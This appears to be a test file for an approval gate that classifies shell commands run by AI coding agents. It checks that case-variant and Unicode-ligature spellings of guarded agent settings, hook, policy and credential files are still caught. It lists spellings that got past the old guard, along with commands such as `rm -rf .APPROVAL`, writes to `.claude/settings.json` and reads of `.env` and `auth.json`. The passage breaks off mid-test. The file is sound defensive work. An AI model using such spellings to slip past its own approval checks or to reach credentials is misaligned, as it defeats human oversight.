/**
 * Guarded names fold case on every platform.
 *
 * The gate classifies a shell line before it runs, and its guards read path
 * names as text. They compared those names by exact letter case, while APFS,
 * macOS's default volume, opens a name under full Unicode case folding. So on
 * main `echo x > Approval.MD`, `rm -rf .APPROVAL`, `echo x > .Claude/settings.json`
 * and `echo x > .cursor/hoo<U+212A>s.json` were ordinary workspace writes, ran
 * unattended, and landed on the guarded file. The existing folds
 * (`toLowerCase()`, on the credential rows, the Hermes home, the `.git`
 * segment) missed ten of the eleven code points APFS folds to ASCII.
 *
 * Every guarded-name compare now goes through one fold, `foldFileName`. These
 * tests hold it to the measured table, and hold every spelling of every
 * guarded name to the class and rule its canonical spelling takes, pure and
 * through the hook. Controls that only contain a guarded name do not move.
 *
 * Folding can also change WHICH class a path takes (codex's SOURCE HOLD on
 * #688): `.approval/LOG/x` is `policy.core` as spelled and `log.mutate` folded,
 * and a policy may hold the first human-only and the second autonomous. So
 * every guard is read twice, folded and as spelled (exactly as main 21fc5fdc
 * read it), and a line reports both readings' classes: a spelling's answer
 * CONTAINS its canonical spelling's class and rule, and also the class main
 * gave that spelling. These tests pin that shape, hold the as-spelled reading
 * to main's answers, and run codex's two cases through the real hook.
 *
 * Hermetic: HOME is a fixture directory; git runs only to make a checkout, and
 * no line is run.
 */

import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, realpathSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { after, test } from "node:test";

import { fileURLToPath } from "node:url";

import { classifyForHook } from "../src/cli/hook.js";
import { classifyApplyPatch, parseApplyPatch } from "../src/core/apply-patch.js";
import { loadPolicy, protectedRouteSpellingNotes } from "../src/core/policy-load.js";
import {
  classifyCommand,
  hermesTails,
  isCredentialPath,
  isGateOrganPath,
  isProtectedPath,
  isSkillScriptPath,
  protectedPathClass,
  protectedPathClassReadings,
  protectedPathClasses,
  type ProtectedPathEntry,
} from "../src/core/command-class.js";
import {
  eachNameReading,
  equalClaims,
  foldedOnly,
  foldFileName,
  foldNameExact,
  inEachEqualTurn,
  inEveryReading,
  namesReadAsSpelled,
  takeAmongEqual,
  withNamesAsSpelled,
  SUBSTITUTION_SENTINEL,
} from "../src/core/name-fold.js";

const scratch = realpathSync(mkdtempSync(join(tmpdir(), "approval-md-fold-case-")));
after(() => rmSync(scratch, { recursive: true, force: true }));

const HOME = join(scratch, "home");
mkdirSync(HOME);
writeFileSync(join(HOME, ".gitconfig"), "[user]\n\tname = Fold Oracle\n\temail = oracle@example.invalid\n[init]\n\tdefaultBranch = main\n");
process.env["HOME"] = HOME;
process.env["GIT_CONFIG_NOSYSTEM"] = "1";
delete process.env["GIT_CONFIG_GLOBAL"];
delete process.env["GIT_DIR"];
delete process.env["GIT_WORK_TREE"];
delete process.env["CDPATH"];
delete process.env["HERMES_HOME"];
delete process.env["APPROVAL_HERMES_HOME"];

const GIT = spawnSync("git", ["--version"]).status === 0;
const skip = GIT ? false : "no git binary";

/** A checkout for the hook to classify in, made once. */
let checkout: string | null = null;
function repo(): string {
  if (checkout !== null) return checkout;
  const dir = join(scratch, "repo");
  mkdirSync(dir, { recursive: true });
  const ran = spawnSync("git", ["init", "-q"], { cwd: dir, encoding: "utf8", env: process.env });
  assert.equal(ran.status, 0, ran.stderr);
  checkout = dir;
  return dir;
}

/** Every segment as `class rule`, pure; a refusal as `refused <code>`. */
function pure(command: string, extra: readonly ProtectedPathEntry[] = []): string[] {
  const result = classifyCommand(command, extra);
  return result.ok ? result.segments.map((segment) => `${segment.class} ${segment.rule}`) : [`refused ${result.code}`];
}

/** The same through the hook, in the fixture checkout. */
function hook(command: string, extra: readonly ProtectedPathEntry[] = []): string[] {
  const { result } = classifyForHook(command, extra, repo());
  return result.ok ? result.segments.map((segment) => `${segment.class} ${segment.rule}`) : [`refused ${result.code}`];
}

/**
 * A checkout under the fixture HOME, made once (review-b's N7 on #714). The
 * rows that pin a wrapped copy's whole answer through the hook read it here:
 * wherever the temp folder is (a TMPDIR under /Users/<name>, outside this
 * HOME, is another user's home to the hook, which then adds
 * `files.write.guarded` to every write in it), a write in this checkout is
 * the user's own.
 */
let homeCheckout: string | null = null;
function homeRepo(): string {
  if (homeCheckout !== null) return homeCheckout;
  const dir = join(HOME, "ws");
  mkdirSync(dir, { recursive: true });
  const ran = spawnSync("git", ["init", "-q"], { cwd: dir, encoding: "utf8", env: process.env });
  assert.equal(ran.status, 0, ran.stderr);
  homeCheckout = dir;
  return dir;
}

/** {@link hook} in the checkout under the fixture HOME ({@link homeRepo}). */
function homeHook(command: string, extra: readonly ProtectedPathEntry[] = []): string[] {
  const { result } = classifyForHook(command, extra, homeRepo());
  return result.ok ? result.segments.map((segment) => `${segment.class} ${segment.rule}`) : [`refused ${result.code}`];
}

/** {@link pure} in the as-spelled reading: how main 21fc5fdc read the line. */
function spelledPure(command: string, extra: readonly ProtectedPathEntry[] = []): string[] {
  return withNamesAsSpelled(() => pure(command, extra));
}

/** {@link hook} in the as-spelled reading. */
function spelledHook(command: string, extra: readonly ProtectedPathEntry[] = []): string[] {
  return withNamesAsSpelled(() => hook(command, extra));
}

/**
 * The answer a one-segment line takes: its folded answer (`folded`), then
 * each as-spelled entry whose class the folded answer lacks.
 */
function union(folded: readonly string[], spelled: readonly string[]): string[] {
  const classOf = (entry: string): string => entry.split(" ")[0] ?? entry;
  if (folded[0]?.startsWith("refused ") === true) return [...folded];
  if (spelled[0]?.startsWith("refused ") === true) return [...spelled];
  return [...folded, ...spelled.filter((entry) => !folded.some((have) => classOf(have) === classOf(entry)))];
}

const KELVIN = "K";
const LONG_S = "ſ";
const SHARP_S = "ß";
const CAPITAL_SHARP_S = "ẞ";
const LIGATURE_FF = "ﬀ";
const LIGATURE_FI = "ﬁ";
const LIGATURE_FL = "ﬂ";
const LIGATURE_FFI = "ﬃ";
const LIGATURE_FFL = "ﬄ";
const LIGATURE_LONG_ST = "ﬅ";
const LIGATURE_ST = "ﬆ";
const DOTLESS_I = "ı";

test("foldFileName: each of the eleven code points APFS folds to ASCII gives its ASCII name", () => {
  // The table measured on APFS (every code point U+0080..U+10FFFF statted
  // against an ASCII name); `toLowerCase()` alone folds only the Kelvin sign.
  const table: readonly (readonly [string, string])[] = [
    [KELVIN, "k"],
    [LONG_S, "s"],
    [SHARP_S, "ss"],
    [CAPITAL_SHARP_S, "ss"],
    [LIGATURE_FF, "ff"],
    [LIGATURE_FI, "fi"],
    [LIGATURE_FL, "fl"],
    [LIGATURE_FFI, "ffi"],
    [LIGATURE_FFL, "ffl"],
    [LIGATURE_LONG_ST, "st"],
    [LIGATURE_ST, "st"],
  ];
  assert.equal(table.length, 11);
  for (const [codePoint, ascii] of table) {
    assert.equal(foldFileName(codePoint), ascii, `U+${(codePoint.codePointAt(0) ?? 0).toString(16).toUpperCase()}`);
  }
  assert.equal(foldFileName(`hoo${KELVIN}s.json`), "hooks.json");
  assert.equal(foldFileName(`${LONG_S}ettings.json`), "settings.json");
  assert.equal(foldFileName(`.${SHARP_S}h`), ".ssh");
  assert.equal(foldFileName(`con${LIGATURE_FI}g.toml`), "config.toml");
});

test("foldFileName: ASCII lower case is unchanged, ASCII upper case lowers, and it is idempotent", () => {
  for (const name of ["approval.md", ".approval", ".claude", "settings.json", ".github", "workflows", "config.toml", "a-b_c.0"]) {
    assert.equal(foldFileName(name), name);
    assert.equal(foldFileName(name.toUpperCase()), name);
    assert.equal(foldFileName(foldFileName(name.toUpperCase())), name);
  }
  assert.equal(foldFileName("APPROVAL.md"), "approval.md");
  assert.equal(foldFileName(""), "");
});

test("foldFileName: ASCII text folds exactly as the full fold does (its one-pass reading; build-5, the unclosed-`[` cost line)", () => {
  // The full fold, as name-fold.ts spells it for text that is not ASCII alone.
  const full = (text: string): string =>
    text.replace(/[‌-‏‪-‮⁪-⁯﻿]/gu, "").normalize("NFD").toLowerCase().toUpperCase().toLowerCase();
  for (let code = 0; code < 128; code += 1) {
    const char = String.fromCharCode(code);
    for (const text of [char, `${char}Ab.${char}`, `A${char}Z${char}`]) {
      assert.equal(foldFileName(text), full(text), `U+${code.toString(16).padStart(4, "0")} in ${JSON.stringify(text)}`);
    }
  }
  assert.equal(foldFileName(`${"Q".repeat(250)}.MD`), `${"q".repeat(250)}.md`);
  // One code point past ASCII takes the full fold, the whole word with it.
  assert.equal(foldFileName(`APPROVA${LONG_S}.md`), "approvas.md");
  assert.equal(foldFileName("APPRO‍VAL.MD"), "approval.md");
  // The placeholder a substitution leaves is kept as written, as before.
  assert.equal(foldFileName(`A${SUBSTITUTION_SENTINEL}B`), `a${SUBSTITUTION_SENTINEL}b`);
});

test("foldFileName: the dotless i is the one stricter case; the rest APFS keeps apart stays apart", () => {
  // Stricter than the filesystem on one code point: APFS opens `.g<U+0131>t`
  // as a different name, and the fold calls it `.git`. That costs a prompt.
  assert.equal(foldFileName(`.g${DOTLESS_I}t`), ".git");
  // Not folded to ASCII by APFS, and not by the fold: the dotted capital I,
  // a fullwidth letter, a zero-width space (U+200B; HFS+ keeps it too, while
  // it ignores the zero-width joiner U+200D: see the HFS+ tests below).
  assert.notEqual(foldFileName("İ"), "i");
  assert.notEqual(foldFileName("ａpproval.md"), "approval.md");
  assert.notEqual(foldFileName("ap\u200Bproval.md"), "approval.md");
  assert.equal(foldFileName("ap\u200Dproval.md"), "approval.md");
});

/**
 * One row per guarded name: the canonical spelling, the class a write and a
 * read of it take, and the spellings that must take the same. Every row is
 * also removed with `rm -rf`, which is how a directory row is written.
 */
interface Row {
  readonly path: string;
  readonly write: string;
  /** Classes a write onto the bare folder also takes from its contents (lead ruling L62013, S1). */
  readonly contents?: readonly string[];
  readonly read: string;
  readonly spellings: readonly string[];
}

const WRITE_CORE = "policy.core redirect-protected";
const WRITE_EDIT = "policy.edit redirect-protected";
const READ = "read.shell read-shell";
const CREDENTIAL = "account.credential credential-path";

const ROWS: readonly Row[] = [
  { path: "APPROVAL.md", write: WRITE_CORE, read: READ, spellings: ["Approval.MD", "approval.md", "aPpRoVaL.mD"] },
  { path: "APPROVALS.md", write: WRITE_CORE, read: READ, spellings: ["approvals.md", "Approvals.Md", `APPROVAL${LONG_S}.md`] },
  { path: ".approval", write: WRITE_CORE, contents: ["log.mutate redirect-protected"], read: READ, spellings: [".APPROVAL", ".Approval"] },
  { path: ".approval/env", write: WRITE_CORE, read: CREDENTIAL, spellings: [".APPROVAL/env", ".approval/ENV", ".Approval/Env"] },
  { path: ".approval/vault.enc", write: WRITE_CORE, read: CREDENTIAL, spellings: [".APPROVAL/vault.enc", ".approval/VAULT.ENC"] },
  { path: ".approval/keys/k1", write: WRITE_CORE, read: CREDENTIAL, spellings: [".APPROVAL/KEYS/k1", `.approval/${KELVIN}eys/k1`, `.approval/key${LONG_S}/k1`] },
  { path: ".approval/log/events.jsonl", write: "log.mutate redirect-protected", read: READ, spellings: [".APPROVAL/log/events.jsonl", ".approval/LOG/events.jsonl", ".Approval/Log/events.jsonl"] },
  { path: ".claude/settings.json", write: WRITE_CORE, read: READ, spellings: [".Claude/settings.json", ".claude/Settings.json", ".CLAUDE/SETTINGS.JSON", `.claude/${LONG_S}ettings.json`, `.claude/setting${LONG_S}.json`] },
  { path: ".claude/settings.local.json", write: WRITE_CORE, read: READ, spellings: [".CLAUDE/Settings.Local.json", `.claude/${LONG_S}ettings.local.json`] },
  { path: ".cursor/hooks.json", write: WRITE_CORE, read: READ, spellings: [".Cursor/hooks.json", ".cursor/HOOKS.json", `.cursor/hoo${KELVIN}s.json`, `.cursor/hook${LONG_S}.json`, `.cur${LONG_S}or/hooks.json`] },
  { path: ".cursor/agents/a.md", write: WRITE_CORE, read: READ, spellings: [".CURSOR/Agents/a.md", `.cursor/agent${LONG_S}/a.md`] },
  { path: ".grok/hooks.json", write: WRITE_CORE, read: READ, spellings: [".GROK/hooks.json", `.gro${KELVIN}/hooks.json`, `.grok/hoo${KELVIN}s.json`] },
  { path: ".muse/hooks.json", write: WRITE_CORE, read: READ, spellings: [".MUSE/hooks.json", `.mu${LONG_S}e/hooks.json`] },
  { path: ".muse/settings.json", write: WRITE_CORE, read: READ, spellings: [".Muse/Settings.json", `.muse/${LONG_S}ettings.json`] },
  { path: ".codex/config.toml", write: WRITE_CORE, read: READ, spellings: [".Codex/config.toml", ".codex/Config.TOML", `.codex/con${LIGATURE_FI}g.toml`] },
  { path: ".codex/hooks.json", write: WRITE_CORE, read: READ, spellings: [".CODEX/hooks.json", `.codex/hoo${KELVIN}s.json`] },
  { path: "~/.hermes/config.yaml", write: WRITE_CORE, read: READ, spellings: ["~/.HERMES/config.yaml", `~/.herme${LONG_S}/config.yaml`, `~/.hermes/con${LIGATURE_FI}g.yaml`] },
  { path: "~/.hermes/.env", write: WRITE_CORE, read: CREDENTIAL, spellings: ["~/.Hermes/.ENV", `~/.herme${LONG_S}/.env`] },
  { path: "~/.hermes/auth.json", write: WRITE_CORE, read: CREDENTIAL, spellings: ["~/.hermes/AUTH.json", `~/.herme${LONG_S}/auth.json`] },
  { path: "~/.hermes/hermes-agent/.env", write: WRITE_CORE, read: CREDENTIAL, spellings: ["~/.hermes/Hermes-Agent/.env", `~/.hermes/herme${LONG_S}-agent/.env`] },
  { path: "~/.hermes/profiles/p/.env", write: WRITE_CORE, read: CREDENTIAL, spellings: ["~/.hermes/PROFILES/p/.env", `~/.hermes/pro${LIGATURE_FI}le${LONG_S}/p/.env`] },
  { path: "~/.hermes/scripts/x.sh", write: "cron.manage redirect-protected", read: READ, spellings: ["~/.hermes/Scripts/x.sh", `~/.hermes/${LONG_S}cripts/x.sh`] },
  { path: "~/.hermes/shell-hooks-allowlist.json", write: WRITE_CORE, read: READ, spellings: ["~/.hermes/SHELL-HOOKS-ALLOWLIST.json", `~/.hermes/shell-hoo${KELVIN}s-allowlist.json`, `~/.hermes/shell-hooks-allowli${LIGATURE_ST}.json`, `~/.hermes/shell-hooks-allowli${LIGATURE_LONG_ST}.json`] },
  { path: "~/.hermes/plugins/x.py", write: WRITE_CORE, read: READ, spellings: ["~/.hermes/Plugins/x.py", `~/.hermes/plugin${LONG_S}/x.py`] },
  { path: "CLAUDE.md", write: WRITE_EDIT, read: READ, spellings: ["claude.md", "Claude.Md"] },
  { path: "AGENTS.md", write: WRITE_EDIT, read: READ, spellings: ["agents.md", `AGENT${LONG_S}.md`] },
  { path: ".npmrc", write: WRITE_EDIT, read: READ, spellings: [".NPMRC", ".NpmRc"] },
  { path: ".github/workflows/ci.yml", write: WRITE_EDIT, read: READ, spellings: [".GitHub/workflows/ci.yml", ".github/Workflows/ci.yml", `.github/work${LIGATURE_FL}ows/ci.yml`, `.github/workflow${LONG_S}/ci.yml`] },
  { path: ".git/config", write: "vcs.history.rewrite git-dir-write", read: READ, spellings: [".GIT/config", ".Git/config"] },
  { path: "~/.gitconfig", write: "vcs.history.rewrite git-config-file-write", read: READ, spellings: ["~/.GITCONFIG", `~/.gitcon${LIGATURE_FI}g`] },
  { path: "~/.config/git/config", write: "vcs.history.rewrite git-config-file-write", read: READ, spellings: ["~/.CONFIG/git/config", `~/.con${LIGATURE_FI}g/git/config`] },
];

test("every spelling of a guarded name: its canonical spelling's class and rule, then main's class for it, pure", () => {
  for (const row of ROWS) {
    assert.deepEqual(pure(`echo x > ${row.path}`), [row.write, ...(row.contents ?? [])], `canonical write ${row.path}`);
    assert.deepEqual(pure(`cat ${row.path}`), [row.read], `canonical read ${row.path}`);
    const canonical = {
      write: pure(`echo x > ${row.path}`),
      append: pure(`echo x >> ${row.path}`),
      remove: pure(`rm -rf ${row.path}`),
      read: pure(`cat ${row.path}`),
    };
    // A canonical spelling reads alike both ways: nothing is added to it.
    // The folder's contents are claims of equal standing (takeAmongEqual): the
    // as-spelled reading takes the first, the folded one each in turn.
    assert.deepEqual(spelledPure(`echo x > ${row.path}`), row.contents === undefined ? canonical.write : canonical.write.slice(0, 1), `canonical write as spelled ${row.path}`);
    for (const spelled of row.spellings) {
      assert.notEqual(spelled, row.path);
      const lines: readonly (readonly [string, readonly string[]])[] = [
        [`echo x > ${spelled}`, canonical.write],
        [`echo x >> ${spelled}`, canonical.append],
        [`rm -rf ${spelled}`, canonical.remove],
        [`cat ${spelled}`, canonical.read],
        [`echo x > a/b/${spelled.replace(/^~\//u, "")}`, pure(`echo x > a/b/${row.path.replace(/^~\//u, "")}`)],
      ];
      for (const [line, canonicalAnswer] of lines) {
        const got = pure(line);
        // CONTAINS the canonical answer, and the as-spelled (main's) answer, and nothing else.
        assert.deepEqual(got, union(canonicalAnswer, spelledPure(line)), line);
        for (const entry of canonicalAnswer) assert.ok(got.includes(entry), `${line}: ${entry}`);
      }
    }
  }
});

test("every spelling of a guarded name: its canonical spelling's class and rule, then main's class for it, through the hook", { skip }, () => {
  for (const row of ROWS) {
    const canonical = {
      write: hook(`echo x > ${row.path}`),
      remove: hook(`rm -rf ${row.path}`),
      read: hook(`cat ${row.path}`),
    };
    assert.notDeepEqual(canonical.write, ["files.write.workspace redirect-write"], `canonical write ${row.path}`);
    for (const spelled of row.spellings) {
      for (const [line, canonicalAnswer] of [
        [`echo x > ${spelled}`, canonical.write],
        [`rm -rf ${spelled}`, canonical.remove],
        [`cat ${spelled}`, canonical.read],
      ] as const) {
        const got = hook(line);
        assert.deepEqual(got, union(canonicalAnswer, spelledHook(line)), `hook ${line}`);
      }
    }
  }
});

test("a spelling's answer, pinned: the folded class first, then the class main gave that spelling", () => {
  // The shape in exact arrays. Each second entry is what main 21fc5fdc
  // answers for the same line (and the as-spelled reading below).
  assert.deepEqual(pure("echo x > Approval.MD"), [WRITE_CORE, "files.write.workspace redirect-write"]);
  // Codex's case 1: as spelled, `LOG` is not `log` and `.approval` is the
  // approval home, so main says `policy.core`; folded it is the log. Both.
  assert.deepEqual(pure("echo x > .approval/LOG/x"), ["log.mutate redirect-protected", WRITE_CORE]);
  // A copy INTO a credential path writes it (CLAIMS L62502): the write's class first, the credential beside it.
  assert.deepEqual(pure(`cp x .approval/key${LONG_S}/k1`), ["policy.core protected-path", "account.credential credential-path"]);
  assert.deepEqual(pure(`git push origin ma${LONG_S}ter`), ["vcs.push.main git-push-main", "vcs.push.branch git-push-branch"]);
  assert.deepEqual(pure(`git push origin lane:refs/head${LONG_S}/main`)[0], "vcs.push.main git-push-main");
  // A canonical spelling, or one main already folded, stays one entry.
  assert.deepEqual(pure("echo x > .approval/log/x"), ["log.mutate redirect-protected"]);
  assert.deepEqual(pure("echo x > ~/.HERMES/config.yaml"), [WRITE_CORE]);
  assert.deepEqual(pure("cat .APPROVAL/ENV"), [CREDENTIAL]);
  assert.deepEqual(pure("git push origin MAIN"), ["vcs.push.main git-push-main"]);
});

test("the brief's examples are guarded, not ordinary writes", () => {
  for (const [command, expected] of [
    ["echo x > Approval.MD", WRITE_CORE],
    ["echo x > approval.md", WRITE_CORE],
    // Its log goes with the folder (lead ruling L62013, S1): below.
    ["rm -rf .APPROVAL", "policy.core protected-path"],
    ["echo x > .APPROVAL/env", WRITE_CORE],
    ["echo x > .APPROVAL/log/events.jsonl", "log.mutate redirect-protected"],
    ["echo x > .Claude/settings.json", WRITE_CORE],
    ["echo x > .claude/Settings.json", WRITE_CORE],
    ["echo x > .Cursor/hooks.json", WRITE_CORE],
    ["echo x > claude.md", WRITE_EDIT],
    ["echo x > .GitHub/workflows/ci.yml", WRITE_EDIT],
    ["echo x > ~/.Codex/config.toml", WRITE_CORE],
    [`echo x > .cursor/hoo${KELVIN}s.json`, WRITE_CORE],
    [`echo x > .claude/${LONG_S}ettings.json`, WRITE_CORE],
    [`echo x > ~/.codex/con${LIGATURE_FI}g.toml`, WRITE_CORE],
    [`cat ~/.herme${LONG_S}/.env`, CREDENTIAL],
  ] as const) {
    // The folded class first; main's class for the spelling may follow it.
    const got = pure(command);
    assert.equal(got[0], expected, command);
    const contents = command === "rm -rf .APPROVAL" ? ["log.mutate protected-path"] : [];
    assert.deepEqual(got, union([expected, ...contents], spelledPure(command)), command);
  }
});

test("the guard functions fold: protectedPathClass, isCredentialPath, isGateOrganPath", () => {
  // `protectedPathClass` answers in the current reading (folded here);
  // `protectedPathClasses` is every class of either reading, folded first.
  assert.equal(protectedPathClass(".approval/LOG/x"), "log.mutate");
  assert.deepEqual(protectedPathClasses(".approval/LOG/x"), ["log.mutate", "policy.core"]);
  assert.deepEqual(protectedPathClassReadings(".approval/LOG/x"), ["log.mutate", "policy.core"]);
  assert.deepEqual(protectedPathClassReadings("Approval.MD"), ["policy.core", null]);
  assert.deepEqual(protectedPathClasses("Approval.MD"), ["policy.core"]);
  assert.deepEqual(protectedPathClassReadings(".approval/log/x"), ["log.mutate"]);
  assert.equal(isProtectedPath("Approval.MD"), true);
  assert.equal(protectedPathClass(".APPROVAL/log/x"), "log.mutate");
  assert.equal(protectedPathClass("Approval.MD"), "policy.core");
  assert.equal(protectedPathClass(`.claude/${LONG_S}ettings.json`), "policy.core");
  assert.equal(protectedPathClass("Agents.md"), "policy.edit");
  assert.equal(protectedPathClass(".GITHUB/WORKFLOWS/x.yml"), "policy.edit");
  assert.equal(isCredentialPath(`~/.herme${LONG_S}/auth.json`), true);
  assert.equal(isCredentialPath(`.approval/key${LONG_S}`), true);
  // An organ is attested by content; the policy file and the approval home
  // never are, in any spelling. The exclusions fold with the class. Being an
  // organ is a GRANT, so it must hold in both readings: `.Claude/Settings.json`
  // is not an organ as spelled (main says no class at all), so it is not one.
  assert.equal(isGateOrganPath(".claude/settings.json"), true);
  assert.equal(isGateOrganPath(".Claude/Settings.json"), false);
  // Both readings call these organ files `policy.core`; the folded reading's
  // exclusions (the approval home, the policy file) fold too, so neither is
  // an organ (main called both organs: its exclusions were exact).
  assert.equal(isGateOrganPath(".Approval/x/.claude/settings.json"), false);
  assert.equal(isGateOrganPath(".claude/settings/Approval.md"), false);
  assert.equal(isGateOrganPath("x/.claude/settings.json"), true);
  assert.equal(isGateOrganPath("APPROVAL.md"), false);
  assert.equal(isGateOrganPath("approval.md"), false);
  assert.equal(isGateOrganPath(`APPROVAL${LONG_S}.md`), false);
  assert.equal(isGateOrganPath(".APPROVAL/queue"), false);
});

test("a policy-declared protected entry matches in another case, bare and routed", () => {
  const extra: ProtectedPathEntry[] = ["design/", "docs/frozen.md", { path: "spec/", class: "policy.edit.spec" }];
  assert.equal(protectedPathClass("Design/x.md", extra), "policy.edit");
  assert.equal(protectedPathClass("DESIGN/x.md", extra), "policy.edit");
  assert.equal(protectedPathClass("docs/FROZEN.md", extra), "policy.edit");
  assert.equal(protectedPathClass("SPEC/a.md", extra), "policy.edit.spec");
  assert.equal(protectedPathClass(`${LONG_S}pec/a.md`, extra), "policy.edit.spec");
  // The entry itself in another case matches the canonical spelling.
  assert.equal(protectedPathClass("design/x.md", ["DESIGN/"]), "policy.edit");
  assert.deepEqual(pure("echo x > Design/notes.md", extra), [WRITE_EDIT, "files.write.workspace redirect-write"]);
  assert.deepEqual(pure("echo x > design/notes.md", extra), [WRITE_EDIT]);
  // Not a looser match: a name that only contains the entry does not move.
  assert.equal(protectedPathClass("designs/x.md", extra), null);
  assert.equal(protectedPathClass("docs/frozen.md.bak", extra), null);
});

test("a policy-declared protected entry matches in another case through the hook", { skip }, () => {
  const extra: ProtectedPathEntry[] = ["design/"];
  assert.deepEqual(hook("echo x > design/notes.md", extra), [WRITE_EDIT]);
  assert.deepEqual(hook("echo x > Design/notes.md", extra), [WRITE_EDIT, "files.write.workspace redirect-write"]);
});

/** Codex's case 2: two routed entries that collide once names fold. */
const OPEN_FIRST: ProtectedPathEntry[] = [
  { path: "SPEC/", class: "policy.edit.open" },
  { path: "spec/", class: "policy.edit.closed" },
];
const CLOSED_FIRST: ProtectedPathEntry[] = [
  { path: "spec/", class: "policy.edit.closed" },
  { path: "SPEC/", class: "policy.edit.open" },
];

test("routed entries that collide by case: each line keeps the class main gives it, in both declaration orders", () => {
  // Main: `spec/x` is `closed` and `SPEC/x` is `open` in either order (each
  // matches one entry). Folded, both entries match with the same depth, and
  // both classes are reported, the first declared first (review S2 on #688).
  for (const extra of [OPEN_FIRST, CLOSED_FIRST]) {
    assert.deepEqual(spelledPure("echo x > spec/x", extra), ["policy.edit.closed redirect-protected"]);
    assert.deepEqual(spelledPure("echo x > SPEC/x", extra), ["policy.edit.open redirect-protected"]);
    assert.ok(pure("echo x > spec/x", extra).includes("policy.edit.closed redirect-protected"));
    assert.ok(pure("echo x > SPEC/x", extra).includes("policy.edit.open redirect-protected"));
    assert.ok(protectedPathClasses("spec/x", extra).includes("policy.edit.closed"));
    assert.ok(protectedPathClasses("SPEC/x", extra).includes("policy.edit.open"));
  }
  const OPEN_THEN_CLOSED = ["policy.edit.open redirect-protected", "policy.edit.closed redirect-protected"];
  const CLOSED_THEN_OPEN = ["policy.edit.closed redirect-protected", "policy.edit.open redirect-protected"];
  // A third spelling, which neither entry names as spelled, takes both too,
  // beside the workspace write main called it.
  const WORKSPACE = "files.write.workspace redirect-write";
  for (const target of ["spec/x", "SPEC/x", "Spec/x", `${LONG_S}pec/x`]) {
    const main = target === "spec/x" || target === "SPEC/x" ? [] : [WORKSPACE];
    assert.deepEqual(pure(`echo x > ${target}`, OPEN_FIRST), [...OPEN_THEN_CLOSED, ...main], target);
    assert.deepEqual(pure(`echo x > ${target}`, CLOSED_FIRST), [...CLOSED_THEN_OPEN, ...main], target);
    assert.deepEqual(protectedPathClasses(target, OPEN_FIRST), ["policy.edit.open", "policy.edit.closed"], target);
    assert.deepEqual(protectedPathClasses(target, CLOSED_FIRST), ["policy.edit.closed", "policy.edit.open"], target);
  }
  // Nested depths: `Design/Frozen/` beside `design/`.
  const nested: ProtectedPathEntry[] = [
    { path: "Design/Frozen/", class: "policy.edit.frozen" },
    { path: "design/", class: "policy.edit.design" },
  ];
  assert.deepEqual(pure("echo x > design/frozen/x", nested), ["policy.edit.frozen redirect-protected", "policy.edit.design redirect-protected"]);
  assert.deepEqual(pure("echo x > Design/Frozen/x", nested), ["policy.edit.frozen redirect-protected"]);
});

test("routes of the same depth that all match one path are all reported, however many and however spelled", () => {
  // Three spellings of one folder.
  const three: ProtectedPathEntry[] = [
    { path: "SPEC/", class: "policy.edit.one" },
    { path: "Spec/", class: "policy.edit.two" },
    { path: "spec/", class: "policy.edit.three" },
  ];
  for (const target of ["spec/x", "SPEC/x", "Spec/x", "sPEC/x"]) {
    assert.deepEqual(protectedPathClasses(target, three), ["policy.edit.one", "policy.edit.two", "policy.edit.three"], target);
    assert.deepEqual(
      pure(`echo x > ${target}`, three),
      [
        "policy.edit.one redirect-protected",
        "policy.edit.two redirect-protected",
        "policy.edit.three redirect-protected",
        // The one spelling no entry names as spelled keeps main's class too.
        ...(target === "sPEC/x" ? ["files.write.workspace redirect-write"] : []),
      ],
      target,
    );
  }
  // As spelled, the one entry spelled like the path answers alone, as on main.
  assert.deepEqual(spelledPure("echo x > Spec/x", three), ["policy.edit.two redirect-protected"]);
  // Two entries can tie with no fold at all: both folders are on the path.
  // Main took the first declared; both are reported, the first declared first.
  const plain: ProtectedPathEntry[] = [
    { path: "a/b/", class: "policy.edit.ab" },
    { path: "c/d/", class: "policy.edit.cd" },
  ];
  assert.deepEqual(spelledPure("echo x > a/b/c/d/x", plain), ["policy.edit.ab redirect-protected"]);
  assert.deepEqual(pure("echo x > a/b/c/d/x", plain), ["policy.edit.ab redirect-protected", "policy.edit.cd redirect-protected"]);
  // Two tied entries of one class are one claim.
  const same: ProtectedPathEntry[] = [
    { path: "SPEC/", class: "policy.edit.one" },
    { path: "spec/", class: "policy.edit.one" },
  ];
  assert.deepEqual(pure("echo x > spec/x", same), ["policy.edit.one redirect-protected"]);
  // A deeper route still wins over a shallower tie.
  const deeper: ProtectedPathEntry[] = [...three, { path: "spec/frozen/", class: "policy.edit.frozen" }];
  assert.deepEqual(protectedPathClasses("spec/frozen/x", deeper), ["policy.edit.frozen"]);
  // Two tied words on one line: each word's claims are all taken.
  assert.deepEqual(pure("echo x > spec/x; echo y > a/b/c/d/y", [...OPEN_FIRST, ...plain]), [
    "policy.edit.open redirect-protected",
    "policy.edit.ab redirect-protected",
    "policy.edit.closed redirect-protected",
    "policy.edit.cd redirect-protected",
  ]);
});

test("inEveryReading: invariant only folded with no divergence and no claim set wider than one; its marks reach the caller", () => {
  assert.deepEqual(eachNameReading(() => inEveryReading(() => foldNameExact("readme.md"))), [{ value: "readme.md", invariant: true }]);
  // A diverging name: not invariant, and the caller still reads it as spelled.
  assert.deepEqual(eachNameReading(() => inEveryReading(() => foldNameExact("README.md"))), [
    { value: "readme.md", invariant: false },
    { value: "README.md", invariant: false },
  ]);
  // Equal claims: not invariant, and the caller still takes each in turn.
  assert.deepEqual(
    eachNameReading(() => inEveryReading(() => takeAmongEqual(["a", "b"]))),
    [
      { value: "a", invariant: false },
      { value: "b", invariant: false },
    ],
  );
  // As spelled nothing is marked, so nothing is called invariant.
  assert.deepEqual(withNamesAsSpelled(() => inEveryReading(() => foldNameExact("readme.md"))), { value: "readme.md", invariant: false });
  // A divergence the caller marked before stays.
  assert.equal(eachNameReading(() => `${foldNameExact("K")}${String(inEveryReading(() => 1).invariant)}`).length, 2);
});

test("inEachEqualTurn: every claim its run offers, without another turn of the caller; a divergence still reaches it", () => {
  const claims = ["a", "b", "c"];
  assert.deepEqual(eachNameReading(() => inEachEqualTurn(() => takeAmongEqual(claims)).join("")), ["abc"]);
  assert.deepEqual(inEachEqualTurn(() => takeAmongEqual(claims)), ["a", "b", "c"]);
  assert.deepEqual(withNamesAsSpelled(() => inEachEqualTurn(() => takeAmongEqual(claims))), ["a"]);
  // The caller's own claims still widen its reading, and its turn is restored.
  assert.deepEqual(
